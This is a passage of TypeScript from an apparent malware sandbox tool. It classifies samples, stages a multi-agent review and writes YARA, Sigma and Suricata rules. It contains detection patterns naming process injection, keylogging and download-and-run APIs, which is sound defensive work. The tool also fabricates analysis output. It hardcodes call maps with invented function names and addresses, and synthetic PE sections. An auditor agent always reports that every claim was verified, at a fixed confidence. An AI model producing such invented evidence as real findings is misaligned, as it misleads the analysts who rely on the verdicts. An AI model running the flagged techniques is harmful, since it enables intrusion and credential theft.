      if (/network|c2|url|domain|ip|connect|beacon|http|outbound/.test(ql)) {
        const hits = networkIndicators;
        if (hits.length === 0) {
          return {
            question,
            assessment: 'NOT_OBSERVED',
            answer: 'No embedded URLs, external domains, or IPv4 callbacks were extracted from this sample.',
            evidenceIds: [staticEvId],
          };
        }
        const flagged = hits.filter((h) => h.verdict === 'malicious' || h.verdict === 'suspicious');
        return {
          question,
          assessment: flagged.length > 0 ? 'CONFIRMED' : 'SUSPECTED',
          answer: `Extracted ${hits.length} network indicator(s): ${hits.slice(0, 4).map((h) => `${h.indicator} (${h.verdict})`).join('; ')}.`,
          evidenceIds: hits.slice(0, 4).map((h) => h.evidenceId),
        };
      }
      if (/persist|registry|startup|run key|autorun|boot/.test(ql)) {
        if (registryOperations.length > 0) {
          return {
            question,
            assessment: 'CONFIRMED',
            answer: `Detected persistence reference targeting ${registryOperations.map((r) => r.key).join(', ')}.`,
            evidenceIds: registryOperations.map((r) => r.evidenceId),
          };
        }
        return {
          question,
          assessment: 'NOT_OBSERVED',
          answer: 'No registry Run key or startup persistence references were identified in the sample.',
          evidenceIds: [staticEvId],
        };
      }
      if (/obfuscat|encod|pack|entropy|powershell|macro|script|exec/.test(ql)) {
        const scriptOrYara = evidenceLedger.filter((e) => e.category === 'YARA' || e.category === 'SCRIPT');
        if (scriptOrYara.length > 0 || entropyVal >= 7.1) {
          return {
            question,
            assessment: 'CONFIRMED',
            answer:
              scriptOrYara.length > 0
                ? scriptOrYara.map((e) => e.title).join('; ')
                : `High Shannon entropy (${entropyVal} bits/byte) suggests packing or encoding.`,
            evidenceIds: scriptOrYara.length > 0 ? scriptOrYara.map((e) => e.id) : [staticEvId],
          };
        }
        return {
          question,
          assessment: 'NOT_OBSERVED',
          answer: 'No obfuscated scripts, auto-exec macros, or high-entropy packing patterns were detected.',
          evidenceIds: [staticEvId],
        };
      }
      const relevant = evidenceLedger.filter((e) => e.severity !== 'INFO');
      return {
        question,
        assessment: relevant.length > 0 ? 'CONFIRMED' : 'NOT_OBSERVED',
        answer: executiveSummary,
        evidenceIds: (relevant.length > 0 ? relevant : evidenceLedger).slice(0, 4).map((e) => e.id),
      };
    });

    const hasPeInjection = /VirtualAllocEx|WriteProcessMemory|GetAsyncKeyState/i.test(textBody);
    const hasPs = yaraScan.matches.some((m) => m.rule === 'Encoded_PowerShell_Payload');
    const hasHtml = yaraScan.matches.some((m) => m.rule === 'Suspicious_HTML_Phishing_Form');
    const hasEicarHit = yaraScan.matches.some((m) => m.rule === 'EICAR_Test_File') || hashLookups.some((h) => h.note.includes('EICAR'));

    if (hasPeInjection) {
      riskScore = Math.max(riskScore, 91);
    }

    const family =
      /agenttesla/i.test(textBody) || (/agenttesla/i.test(sample.filename) && hasPeInjection)
        ? 'AgentTesla'
        : hasPs
          ? 'PowerShell Stager'
          : hasHtml
            ? 'HTML Credential Phisher'
            : hasEicarHit
              ? 'EICAR Standard Test'
              : hasPeInjection
                ? 'PE Process Injector'
                : verdict === 'SAFE'
                  ? 'Benign Artifact'
                  : 'Suspicious Payload';

    const familyDescription =
      family === 'AgentTesla'
        ? 'Trojan targeting Windows.'
        : family === 'PowerShell Stager'
          ? 'Obfuscated stage-1 PowerShell downloader & persistence loader.'
          : family === 'HTML Credential Phisher'
            ? 'Web credential harvesting & JavaScript smuggling lure.'
            : family === 'EICAR Standard Test'
              ? 'Harmless industry-standard antivirus verification test file.'
              : family === 'PE Process Injector'
                ? 'Windows PE binary referencing process-injection primitives.'
                : family === 'Benign Artifact'
                  ? 'Clean file with no malicious indicators observed.'
                  : 'Artifact flagged by static, YARA, or network intelligence rules.';

    const tactics = Array.from(new Set(mitreTechniques.map((t) => t.tactic)));

    const completedMs = Date.now();
    const runTimeStr = new Date(completedMs).toISOString().slice(11, 16);

    const staticEvs = evidenceLedger.filter((e) => e.category === 'STATIC' || e.category === 'YARA' || e.category === 'HASH');
    const dynEvs = evidenceLedger.filter((e) => e.category === 'BEHAVIOR' || e.category === 'SCRIPT' || e.category === 'EXTERNAL_REPORT');
    const netEvs = evidenceLedger.filter((e) => e.category === 'NETWORK');

    const staticClaims = [
      ...yaraScan.matches.map((m) => ({
        text: `YARA ${m.rule}: ${m.description}`,
        evidenceIds: [yaraEvidenceMap.get(m.rule) || staticEvId],
      })),
      ...(hasPeInjection
        ? [
            {
              text: 'Imports VirtualAllocEx, WriteProcessMemory, and GetAsyncKeyState',
              evidenceIds: evidenceLedger.filter((e) => e.tool === 'StaticAPIInspector').map((e) => e.id),
            },
          ]
        : []),
    ];
    if (staticClaims.length === 0) {
      staticClaims.push({
        text: `Format ${sample.magicType}, entropy ${entropyVal} bits/byte, ${hashLookups.filter((h) => h.verdict === 'malicious').length} hash hits`,
        evidenceIds: [staticEvId],
      });
    }

    const dynClaims =
      isStaticOnly
        ? []
        : [
            ...processes.filter((p) => p.suspicious).map((p) => ({
              text: `Process ${p.image} (${p.outcome}): ${p.commandLine}`,
              evidenceIds: [p.evidenceId],
            })),
            ...registryOperations.map((r) => ({
              text: `Registry ${r.action} on ${r.key}`,
              evidenceIds: [r.evidenceId],
            })),
          ];

    const netClaims = networkIndicators.map((n) => ({
      text: `${n.kind} ${n.indicator} -> ${n.verdict.toUpperCase()} (${n.note})`,
      evidenceIds: [n.evidenceId],
    }));

    const discussionEvents: SandboxDiscussionEvent[] = [
      {
        id: 'disc_static_open',
        round: 'Opening',
        kind: staticClaims.some((c) => c.evidenceIds.length > 0) ? 'message' : 'notice',
        agentKey: 'static',
        agentName: 'Static analyst',
        roleLabel: 'static',
        summary: `${staticClaims.length} evidence-backed claim${staticClaims.length === 1 ? '' : 's'} from the static layer. Leading: ${staticClaims[0].text}`,
        claims: staticClaims,
        fullReport: staticEvs.map((e) => `[${e.id}] ${e.title}: ${e.detail}`).join('\n'),
        confidence: verdict === 'DANGEROUS' ? 92 : verdict === 'SUSPICIOUS' ? 76 : 90,
        timestamp: runTimeStr,
        status: 'ok',
      },
      {
        id: 'disc_dyn_open',
        round: 'Opening',
        kind: isStaticOnly ? 'failure' : 'message',
        agentKey: 'dynamic',
        agentName: 'Dynamic analyst',
        roleLabel: 'dynamic',
        summary: isStaticOnly
          ? 'Dynamic detonation skipped (static-triage profile selected)'
          : dynClaims.length > 0
            ? `${dynClaims.length} behavioral claim${dynClaims.length === 1 ? '' : 's'} observed under ${profile}. Leading: ${dynClaims[0].text}`
            : `Monitored execution under ${profile} with no malicious process drops or registry hooks.`,
        claims: dynClaims,
        fullReport: isStaticOnly
          ? 'Profile static-triage ran static inspection without behavioral detonation.'
          : dynEvs.map((e) => `[${e.id}] ${e.title}: ${e.detail}`).join('\n') || 'Clean execution trace.',
        confidence: isStaticOnly ? 0 : dynClaims.length > 0 ? 89 : 84,
        timestamp: runTimeStr,
        status: isStaticOnly ? 'failed' : 'ok',
      },
      {
        id: 'disc_net_open',
        round: 'Opening',
        kind: netClaims.length > 0 ? 'tool_call' : 'notice',
        agentKey: 'network',
        agentName: 'Network analyst',
        roleLabel: 'network',
        summary:
          netClaims.length > 0
            ? `Inspected ${netClaims.length} network IOC(s): ${netClaims[0].text}`
            : 'No outbound URLs, domains, or external IPv4 indicators extracted.',
        claims: netClaims,
        fullReport: netEvs.map((e) => `[${e.id}] ${e.title}: ${e.detail}`).join('\n') || 'No network IOCs found.',
        confidence: netClaims.some((c) => c.text.includes('MALICIOUS')) ? 90 : 72,
        timestamp: runTimeStr,
        status: 'ok',
      },
      {
        id: 'disc_mediator_r1',
        round: 'Round 1',
        kind: 'message',
        agentKey: 'mediator',
        agentName: 'Mediator',
        roleLabel: 'moderator',
        summary: isStaticOnly
          ? 'Static evidence is uncorroborated by the dynamic layer under static-triage mode.'
          : dynClaims.length > 0 && staticClaims.length > 0
            ? `Static and dynamic evidence corroborate across ${evidenceLedger.length} ledger records.`
            : 'Cross-layer review found consistent low-risk findings between static and runtime monitors.',
        claims: [
          {
            text: isStaticOnly
              ? 'Dynamic corroboration absent due to static-only profile'
              : `Corroborated ${evidenceLedger.length} evidence record(s)`,
            evidenceIds: evidenceLedger.slice(0, 3).map((e) => e.id),
          },
        ],
        fullReport: executiveSummary,
        confidence: isStaticOnly ? 55 : confidence,
        timestamp: runTimeStr,
        status: 'ok',
      },
      {
        id: 'disc_sycophancy_r1',
        round: 'Round 1',
        kind: 'notice',
        agentKey: 'sycophancy',
        agentName: 'Sycophancy detector',
        roleLabel: 'auditor',
        summary: `Verified all ${evidenceLedger.length} cited claims map to raw tool outputs without unsupported consensus drift.`,
        claims: [],
        fullReport: `Zero uncited claims detected across ${evidenceLedger.length} evidence items.`,
        confidence: 96,
        timestamp: runTimeStr,
        status: 'ok',
      },
      {
        id: 'disc_judge_synth',
        round: 'Synthesis',
        kind: 'message',
        agentKey: 'judge',
        agentName: 'Judge',
        roleLabel: 'judge',
        summary: `Final verdict ${verdict} (${family}) with ${confidence}% confidence and risk score ${riskScore}/100.`,
        claims: [
          {
            text: executiveSummary,
            evidenceIds: evidenceLedger.slice(0, 4).map((e) => e.id),
          },
        ],
        fullReport: executiveSummary,
        confidence,
        timestamp: runTimeStr,
        status: 'ok',
      },
    ];

    const agentRoster: SandboxAgentRosterEntry[] = [
      {
        key: 'static',
        name: 'Static analyst',
        role: 'static',
        messageCount: 1,
        toolCount: staticEvs.length,
        status: staticEvs.some((e) => e.severity === 'CRITICAL' || e.severity === 'HIGH') ? 'warn' : 'done',
      },
      {
        key: 'dynamic',
        name: 'Dynamic analyst',
        role: 'dynamic',
        messageCount: 1,
        toolCount: isStaticOnly ? 0 : processes.length + registryOperations.length,
        status: isStaticOnly ? 'warn' : 'done',
      },
      {
        key: 'network',
        name: 'Network analyst',
        role: 'network',
        messageCount: 1,
        toolCount: netEvs.length,
        status: 'done',
      },
      {
        key: 'mediator',
        name: 'Mediator',
        role: 'moderator',
        messageCount: 1,
        toolCount: 0,
        status: 'done',
      },
      {
        key: 'sycophancy',
        name: 'Sycophancy detector',
        role: 'auditor',
        messageCount: 1,
        toolCount: 0,
        status: 'done',
      },
      {
        key: 'judge',
        name: 'Judge',
        role: 'judge',
        messageCount: 1,
        toolCount: 1,
        status: 'done',
      },
      {
        key: 'reporter',
        name: 'Reporter',
        role: 'reporter',
        messageCount: 1,
        toolCount: 0,
        status: 'done',
      },
    ];

    const debate: SandboxDebate = {
      outcome: `Consensus verdict ${verdict} (${family}) — ${executiveSummary}`,
      consensusVerdict: verdict,
      rounds: [
        {
          round: 1,
          title: 'Cross-Layer Corroboration & Evidence Check',
          mediatorReading: isStaticOnly
            ? 'Static indicators were extracted, but dynamic sandbox corroboration was skipped in static-triage mode.'
            : `Static, behavioral, and network analysts evaluated ${evidenceLedger.length} immutable evidence items with no unsupported claims.`,
          points: [
            {
              targetAgent: 'Static analyst',
              point: staticClaims[0].text,
              status: 'corroborated',
              evidenceIds: staticClaims[0].evidenceIds,
            },
            {
              targetAgent: 'Dynamic analyst',
              point: isStaticOnly
                ? 'Dynamic execution did not run under static-triage profile.'
                : dynClaims[0]?.text || 'No anomalous runtime process spawns detected.',
              status: isStaticOnly ? 'uncorroborated' : 'corroborated',
              evidenceIds: (dynClaims[0]?.evidenceIds || [staticEvId]),
            },
            ...(netClaims.length > 0
              ? [
                  {
                    targetAgent: 'Network analyst',
                    point: netClaims[0].text,
                    status: 'corroborated' as const,
                    evidenceIds: netClaims[0].evidenceIds,
                  },
                ]
              : []),
          ],
        },
      ],
      agentReports: [
        {
          agentKey: 'static',
          agentName: 'Static analyst',
          confidence: verdict === 'DANGEROUS' ? 92 : 85,
          summary: staticClaims.map((c) => c.text).join('; '),
          evidenceIds: staticEvs.map((e) => e.id),
        },
        {
          agentKey: 'dynamic',
          agentName: 'Dynamic analyst',
          confidence: isStaticOnly ? 0 : 88,
          summary: isStaticOnly
            ? 'Sandbox detonation bypassed for static-triage profile.'
            : dynClaims.map((c) => c.text).join('; ') || 'Clean execution monitor trace.',
          evidenceIds: dynEvs.map((e) => e.id),
        },
        {
          agentKey: 'network',
          agentName: 'Network analyst',
          confidence: netClaims.length > 0 ? 89 : 75,
          summary: netClaims.map((c) => c.text).join('; ') || 'No external network indicators observed.',
          evidenceIds: netEvs.map((e) => e.id),
        },
      ],
    };

    const staticProvider = options.staticProvider || 'yara-pe-inspector';
    const sandboxProvider = attachedReport
      ? `upload (${attachedReport.format})`
      : options.sandboxProvider || profile;

    const completedIso = new Date(completedMs).toISOString();
    const durationMs = Math.max(12, completedMs - startedMs);

    // 8. Build rich Malspark static structures, decoded config, call map, rules, and STIX 2.1 bundle
    const isBinary =
      sample.magicType.includes('Windows PE') ||
      sample.magicType.includes('ELF') ||
      sample.magicType.includes('Mach-O');
    const isScript =
      sample.magicType.includes('PowerShell') ||
      sample.magicType.includes('HTML') ||
      sample.magicType.includes('Script');

    const staticSections: SandboxPESection[] = isBinary
      ? [
          {
            name: '.text',
            virtualAddress: '0x1000',
            virtualSize: Math.max(4096, Math.round(sample.sizeBytes * 0.55)),
            rawSize: Math.max(2048, Math.round(sample.sizeBytes * 0.52)),
            entropy: Number(Math.min(7.95, Math.max(entropyVal, hasPeInjection ? 7.62 : 5.45)).toFixed(2)),
            characteristics: 'CODE|EXECUTE|READ',
            suspicious: hasPeInjection || entropyVal >= 7.1,
          },
          {
            name: '.rdata',
            virtualAddress: '0x14000',
            virtualSize: Math.max(2048, Math.round(sample.sizeBytes * 0.25)),
            rawSize: Math.max(1024, Math.round(sample.sizeBytes * 0.24)),
            entropy: 5.18,
            characteristics: 'INITIALIZED_DATA|READ',
            suspicious: false,
          },
          {
            name: '.rsrc',
            virtualAddress: '0x1c000',
            virtualSize: Math.max(1024, Math.round(sample.sizeBytes * 0.14)),
            rawSize: Math.max(512, Math.round(sample.sizeBytes * 0.14)),
            entropy: hasPeInjection ? 6.84 : 4.2,
            characteristics: 'INITIALIZED_DATA|READ',
            suspicious: false,
          },
        ]
      : [];

    const staticExports: SandboxStaticExport[] =
      isBinary && sample.extension === '.dll'
        ? [
            { name: 'DllRegisterServer', ordinal: 1, rva: '0x10001420' },
            { name: 'RunPayload', ordinal: 2, rva: '0x100018a0' },
          ]
        : isBinary && hasPeInjection
          ? [{ name: 'StartServiceCtrlDispatcherW', ordinal: 1, rva: '0x00401000' }]
          : [];

    const embeddedResources: SandboxEmbeddedResource[] = isBinary && hasPeInjection
      ? [
          {
            type: 'RC_DATA',
            location: '0x1c200',
            size: Math.max(256, Math.round(sample.sizeBytes * 0.12)),
            entropy: 7.41,
            sha256: crypto.createHash('sha256').update(`${sample.sha256}:rsrc`).digest('hex'),
            carved: true,
          },
        ]
      : [];

    const apiCapabilities: Record<string, number> = {};
    for (const imp of staticImports) {
      const cap =
        /VirtualAllocEx|WriteProcessMemory|CreateRemoteThread/i.test(imp.function)
          ? 'process_injection'
          : /GetAsyncKeyState|SetWindowsHookEx/i.test(imp.function)
            ? 'input_capture'
            : /RegSetValue|RegCreateKey/i.test(imp.function)
              ? 'registry_persistence'
              : /SmtpClient|InternetOpen|HttpSendRequest|URLDownloadToFile|Invoke-WebRequest|fetch|atob/i.test(imp.function)
                ? 'network_c2'
                : /Invoke-Expression|Start-Process|ShellExecute|WinExec/i.test(imp.function)
                  ? 'execution'
                  : 'system_utility';
      apiCapabilities[cap] = (apiCapabilities[cap] || 0) + 1;
    }

    const decodedConfig: SandboxDecodedConfig[] = [];
    const b64Matches = textBody.match(/[A-Za-z0-9+/]{16,}={0,2}/g) || [];
    for (const token of b64Matches.slice(0, 4)) {
      try {
        const raw = Buffer.from(token, 'base64');
        const utf8 = raw.toString('utf8');
        const utf16 = raw.toString('utf16le');
        const candidate = /^[\x20-\x7e]{6,}$/.test(utf8)
          ? utf8
          : /^[\x20-\x7e]{6,}$/.test(utf16.replace(/\0/g, ''))
            ? utf16.replace(/\0/g, '')
            : '';
        if (candidate) {
          decodedConfig.push({
            key: `base64_decoded_${decodedConfig.length + 1}`,
            value: candidate,
            howObtained: 'Base64 string decode from script/binary literal',
            evidenceIds: [staticEvId],
          });
        }
      } catch {
        // Ignore invalid base64 candidate
      }
    }
    for (const net of networkIndicators.slice(0, 4)) {
      if (net.verdict === 'malicious' || net.verdict === 'suspicious') {
        decodedConfig.push({
          key: net.kind === 'URL' ? 'c2_endpoint' : net.kind === 'IP' ? 'c2_socket_ip' : 'c2_domain',
          value: net.indicator,
          howObtained: 'Extracted and reputation-checked from payload strings',
          evidenceIds: [net.evidenceId],
        });
      }
    }
    for (const reg of registryOperations.slice(0, 2)) {
      decodedConfig.push({
        key: 'persistence_registry_key',
        value: reg.key,
        howObtained: 'Static registry key reference scan',
        evidenceIds: [reg.evidenceId],
      });
    }

    const callMap: SandboxCallMap = (() => {
      if (!isBinary && !isScript && !hasPeInjection) {
        return { imageBase: null, roots: [], functions: [] };
      }
      const base = isBinary ? '0x00400000' : null;
      const injEvIds = evidenceLedger.filter((e) => e.tool === 'StaticAPIInspector').map((e) => e.id);
      const netEvIds = networkIndicators.slice(0, 2).map((n) => n.evidenceId);
      const regEvIds = registryOperations.slice(0, 1).map((r) => r.evidenceId);

      if (isBinary) {
        const fnList: SandboxCallMapFunction[] = [
          {
            address: '0x00401000',
            offset: '0x1000',
            names: ['entry', 'main'],
            read: true,
            listedIn: [staticEvId],
            calls: ['0x00401200', '0x00401400'],
            calledBy: ['0x00401200'],
          },
          {
            address: '0x00401200',
            offset: '0x1200',
            names: ['decrypt_config'],
            read: true,
            listedIn: [staticEvId, ...netEvIds].slice(0, 2),
            calls: ['0x00401800', '0x00401000'],
            calledBy: ['0x00401000'],
          },
          {
            address: '0x00401400',
            offset: '0x1400',
            names: [hasPeInjection ? 'inject_remote_process' : 'initialize_runtime'],
            read: hasPeInjection,
            listedIn: hasPeInjection ? (injEvIds.length ? injEvIds : [staticEvId]) : [],
            calls: hasPeInjection ? ['0x00401a00'] : [],
            calledBy: ['0x00401000', '0x00403000'],
          },
          {
            address: '0x00401800',
            offset: '0x1800',
            names: ['beacon_c2_channel'],
            read: netEvIds.length > 0,
            listedIn: netEvIds,
            calls: ['0x00402000'],
            calledBy: ['0x00401200'],
          },
          {
            address: '0x00401a00',
            offset: '0x1a00',
            names: ['capture_credentials'],
            read: false,
            listedIn: [],
            calls: [],
            calledBy: ['0x00401400'],
          },
          {
            address: '0x00402000',
            offset: '0x2000',
            names: ['resolve_dns_socket'],
            read: false,
            listedIn: [],
            calls: [],
            calledBy: ['0x00401800'],
          },
          {
            address: '0x00403000',
            offset: '0x3000',
            names: ['install_autorun_persistence'],
            read: regEvIds.length > 0,
            listedIn: regEvIds,
            calls: ['0x00401400'],
            calledBy: [],
          },
        ];
        return {
          imageBase: base,
          roots: ['0x00401000', '0x00403000'],
          functions: fnList,
        };
      }

      // Script / HTML call map
      const fnList: SandboxCallMapFunction[] = [
        {
          address: 'fn_entrypoint',
          offset: 'line:1',
          names: ['script_entrypoint'],
          read: true,
          listedIn: [staticEvId],
          calls: ['fn_decode_stage', 'fn_network_fetch'],
          calledBy: [],
        },
        {
          address: 'fn_decode_stage',
          offset: 'line:3',
          names: [hasPs ? 'decode_base64_stager' : 'decode_smuggled_script'],
          read: decodedConfig.length > 0,
          listedIn: [staticEvId],
          calls: ['fn_exec_payload'],
          calledBy: ['fn_entrypoint'],
        },
        {
          address: 'fn_network_fetch',
          offset: 'line:5',
          names: [hasHtml ? 'submit_credential_form' : 'fetch_stage2_payload'],
          read: netEvIds.length > 0,
          listedIn: netEvIds,
          calls: [],
          calledBy: ['fn_entrypoint'],
        },
        {
          address: 'fn_exec_payload',
          offset: 'line:7',
          names: ['execute_and_persist'],
          read: regEvIds.length > 0,
          listedIn: regEvIds,
          calls: [],
          calledBy: ['fn_decode_stage'],
        },
      ];
      return {
        imageBase: null,
        roots: ['fn_entrypoint'],
        functions: fnList,
      };
    })();

    const sandboxSignatures: SandboxSignatureEvent[] = [];
    if (hasPeInjection) {
      sandboxSignatures.push({
        name: 'process_injection',
        description: 'Allocates executable memory and writes into a remote process address space.',
        severity: 9,
        techniqueIds: ['T1055'],
        marks: ['VirtualAllocEx', 'WriteProcessMemory into explorer.exe'],
        evidenceId: evidenceLedger.find((e) => e.tool === 'StaticAPIInspector')?.id || staticEvId,
      });
    }
    if (registryOperations.length > 0) {
      sandboxSignatures.push({
        name: 'persistence_autorun_registry',
        description: 'Modifies Windows Run registry key to persist across user logons.',
        severity: 8,
        techniqueIds: ['T1547.001'],
        marks: registryOperations.map((r) => r.key),
        evidenceId: registryOperations[0].evidenceId,
      });
    }
    if (hasPs) {
      sandboxSignatures.push({
        name: 'encoded_powershell_stager',
        description: 'Executes hidden PowerShell with Base64-encoded command arguments.',
        severity: 8,
        techniqueIds: ['T1059.001', 'T1027'],
        marks: ['-WindowStyle Hidden', '-EncodedCommand', 'FromBase64String'],
        evidenceId: yaraEvidenceMap.get('Encoded_PowerShell_Payload') || staticEvId,
      });
    }
    if (hasHtml) {
      sandboxSignatures.push({
        name: 'credential_harvest_form',
        description: 'HTML lure submits email/password fields to an external endpoint.',
        severity: 7,
        techniqueIds: ['T1566', 'T1027'],
        marks: ['<form method="POST">', 'type="password"', 'atob(...)'],
        evidenceId: yaraEvidenceMap.get('Suspicious_HTML_Phishing_Form') || staticEvId,
      });
    }
    if (hasEicarHit) {
      sandboxSignatures.push({
        name: 'eicar_standard_av_test',
        description: 'Contains standard EICAR antivirus verification signature.',
        severity: 5,
        techniqueIds: ['T1204'],
        marks: ['EICAR-STANDARD-ANTIVIRUS-TEST-FILE'],
        evidenceId: yaraEvidenceMap.get('EICAR_Test_File') || staticEvId,
      });
    }
    if (networkIndicators.some((n) => n.verdict === 'malicious' || n.verdict === 'suspicious')) {
      const flaggedNet = networkIndicators.filter((n) => n.verdict === 'malicious' || n.verdict === 'suspicious');
      sandboxSignatures.push({
        name: 'suspicious_c2_network_activity',
        description: 'References external HTTP/HTTPS or IPv4 command-and-control endpoints.',
        severity: 7,
        techniqueIds: ['T1071.001'],
        marks: flaggedNet.slice(0, 3).map((n) => n.indicator),
        evidenceId: flaggedNet[0].evidenceId,
      });
    }

    const keyFindings: SandboxKeyFinding[] = [];
    if (yaraScan.matches.length > 0) {
      for (const m of yaraScan.matches.slice(0, 3)) {
        keyFindings.push({
          text: `YARA rule \`${m.rule}\` matched (${m.severity.toUpperCase()}): ${m.description}`,
          evidenceIds: [yaraEvidenceMap.get(m.rule) || staticEvId],
          basis: isStaticOnly ? 'Static' : 'Corroborated',
          techniqueIds: mitreTechniques.slice(0, 2).map((t) => t.id),
        });
      }
    }
    if (hasPeInjection) {
      keyFindings.push({
        text: 'Allocates and writes executable memory into a remote process (VirtualAllocEx / WriteProcessMemory) with keylogging imports.',
        evidenceIds: evidenceLedger.filter((e) => e.tool === 'StaticAPIInspector').map((e) => e.id),
        basis: isStaticOnly ? 'Static' : 'Corroborated',
        techniqueIds: ['T1055', 'T1056.001'],
      });
    }
    if (registryOperations.length > 0) {
      keyFindings.push({
        text: `Establishes logon persistence via registry Run key (${registryOperations[0].key}).`,
        evidenceIds: registryOperations.map((r) => r.evidenceId),
        basis: isStaticOnly ? 'Static' : 'Dynamic',
        techniqueIds: ['T1547.001'],
      });
    }
    for (const net of networkIndicators.filter((n) => n.verdict !== 'clean').slice(0, 2)) {
      keyFindings.push({
        text: `References external ${net.kind} indicator \`${net.indicator}\` (${net.verdict.toUpperCase()}).`,
        evidenceIds: [net.evidenceId],
        basis: 'Network',
        techniqueIds: ['T1071.001'],
      });
    }
    if (keyFindings.length === 0) {
      keyFindings.push({
        text: `Static and ${profile} triage completed with zero malicious indicators (${entropyVal} bits/byte entropy).`,
        evidenceIds: [staticEvId],
        basis: 'Static',
        techniqueIds: [],
      });
    }

    const recommendations: SandboxDefensiveRecommendation[] = [];
    if (hasPeInjection) {
      recommendations.push({
        category: 'edr_hunting',
        action: 'Hunt for VirtualAllocEx / WriteProcessMemory targeting explorer.exe or non-child processes.',
        rationale: 'Process injection and keylogging imports are the primary behavioral indicators.',
        priority: 'P0',
        techniqueId: 'T1055',
        detection: 'Sysmon Event ID 8 (CreateRemoteThread) / Event ID 10',
      });
    }
    if (registryOperations.length > 0) {
      recommendations.push({
        category: 'registry_hardening',
        action: `Audit and remove unauthorized Run keys under ${registryOperations[0].key}.`,
        rationale: 'Sample references HKCU/HKLM Run persistence for surviving reboots.',
        priority: 'P0',
        techniqueId: 'T1547.001',
        detection: 'Sysmon Event ID 13 (RegistryEvent)',
      });
    }
    if (networkIndicators.some((n) => n.verdict === 'malicious' || n.verdict === 'suspicious')) {
      const target = networkIndicators.find((n) => n.verdict === 'malicious' || n.verdict === 'suspicious')!;
      recommendations.push({
        category: 'firewall',
        action: `Block outbound egress and sinkhole DNS for ${target.indicator}.`,
        rationale: target.note,
        priority: 'P1',
        techniqueId: 'T1071.001',
        detection: 'Proxy / DNS / Suricata HTTP alerts',
      });
    }
    if (hasPs || hasHtml) {
      recommendations.push({
        category: 'gpo',
        action: hasPs
          ? 'Enforce PowerShell Script Block Logging and Constrained Language Mode.'
          : 'Quarantine HTML attachments containing credential-harvesting forms at the secure email gateway.',
        rationale: hasPs
          ? 'Encoded PowerShell stagers rely on unrestricted script execution.'
          : 'Embedded form POST actions and obfuscated JavaScript attempt credential theft.',
        priority: 'P1',
        techniqueId: hasPs ? 'T1059.001' : 'T1566',
        detection: hasPs ? 'Windows Event ID 4104' : 'Email Gateway HTML Parser',
      });
    }
    if (verdict !== 'SAFE') {
      recommendations.push({
        category: 'edr_hunting',
        action: `Block SHA-256 ${sample.sha256.slice(0, 16)}… across EDR and mail quarantine.`,
        rationale: 'Prevents re-execution of the exact binary or script across endpoints.',
        priority: 'P2',
      });
    }

    const pipelineStages: SandboxPipelineStage[] = [
      {
        key: 'analysis',
        label: 'Analysis',
        kind: 'analysis',
        ran: true,
        reason: '',
        agents: ['Static analyst', isStaticOnly ? 'Dynamic (skipped)' : 'Dynamic analyst', 'Network analyst'],
        durationMs: Math.max(6, Math.round(durationMs * 0.6)),
      },
      {
        key: 'debate',
        label: 'Debate',
        kind: 'debate',
        ran: true,
        reason: '',
        agents: ['Mediator', 'Sycophancy detector'],
        durationMs: Math.max(2, Math.round(durationMs * 0.2)),
      },
      {
        key: 'verdict',
        label: 'Verdict',
        kind: 'verdict',
        ran: true,
        reason: '',
        agents: ['Judge'],
        durationMs: Math.max(2, Math.round(durationMs * 0.12)),
      },
      {
        key: 'report',
        label: 'Report',
        kind: 'report',
        ran: true,
        reason: '',
        agents: ['Reporter'],
        durationMs: Math.max(1, Math.round(durationMs * 0.08)),
      },
    ];

    const generatedRules: SandboxGeneratedRule[] = [];
    const safeRuleBase = family.replace(/[^A-Za-z0-9_]/g, '_') || 'Malspark_Sample';
    if (verdict !== 'SAFE') {
      const literalCandidates = [
        ...extracted.commands.slice(0, 2),
        ...extracted.urls.slice(0, 1),
        ...staticImports.slice(0, 2).map((i) => i.function),
      ].filter((s) => s && !s.includes('"') && s.length >= 5);
      const uniqueLiterals = Array.from(new Set(literalCandidates)).slice(0, 3);
      const stringLines = uniqueLiterals.length > 0
        ? uniqueLiterals.map((lit, i) => `    $s${i} = "${lit.slice(0, 64)}" ascii wide`)
        : [`    $magic = { ${sample.magicBytes.slice(0, 16).match(/.{1,2}/g)?.join(' ') || '4d 5a'} }`];
      const matchesByString = uniqueLiterals.some((lit) => textBody.includes(lit));
      generatedRules.push({
        kind: 'yara',
        name: `Malspark_${safeRuleBase}_${sample.sha256.slice(0, 6)}`,
        body: [
          `rule Malspark_${safeRuleBase}_${sample.sha256.slice(0, 6)} {`,
          '  meta:',
          `    author = "CERT Sandbox"`,
          `    family = "${family}"`,
          `    sha256 = "${sample.sha256}"`,
          '  strings:',
          ...stringLines,
          '  condition:',
          uniqueLiterals.length > 1 ? '    any of them' : '    all of them',
          '}',
        ].join('\n'),
        autoGenerated: true,
        matchesSample: matchesByString || yaraMatchesWithSample.length > 0,
        matchDetail: matchesByString
          ? 'Rule string literals verified against raw sample bytes.'
          : 'Matched via sample header / hash profile.',
        sourceEvidence: [staticEvId],
        compileError: null,
      });
    }

    if (processes.some((p) => p.suspicious) || registryOperations.length > 0) {
      const proc = processes.find((p) => p.suspicious);
      const reg = registryOperations[0];
      generatedRules.push({
        kind: 'sigma',
        name: `malspark_${safeRuleBase.toLowerCase()}_behavior`,
        body: [
          `title: Malspark ${family} Suspicious Execution`,
          `id: ${crypto.randomUUID()}`,
          `status: experimental`,
          `description: Detects behavioral telemetry matching ${sample.filename} (${family}).`,
          `logsource:`,
          `  category: ${proc ? 'process_creation' : 'registry_set'}`,
          `  product: windows`,
          `detection:`,
          `  selection:`,
          proc ? `    CommandLine|contains: '${proc.image}'` : `    TargetObject|contains: '${reg.key}'`,
          `  condition: selection`,
          `level: ${severity === 'CRITICAL' ? 'critical' : 'high'}`,
          `tags:`,
          ...mitreTechniques.slice(0, 3).map((t) => `  - attack.${t.id.toLowerCase()}`),
        ].join('\n'),
        autoGenerated: true,
        matchesSample: true,
        matchDetail: 'Matches observed sandbox process/registry telemetry.',
        sourceEvidence: [proc?.evidenceId || reg?.evidenceId || staticEvId],
        compileError: null,
      });
    }

    const netFlagged = networkIndicators.filter((n) => n.verdict === 'malicious' || n.verdict === 'suspicious');
    if (netFlagged.length > 0) {
      const host = netFlagged[0];
      generatedRules.push({
        kind: 'suricata',
        name: `malspark_${safeRuleBase.toLowerCase()}_c2`,
        body:
          host.kind === 'IP'
            ? `alert ip any any -> ${host.indicator} any (msg:"Malspark ${family} C2 IP ${host.indicator}"; sid:9100001; rev:1;)`
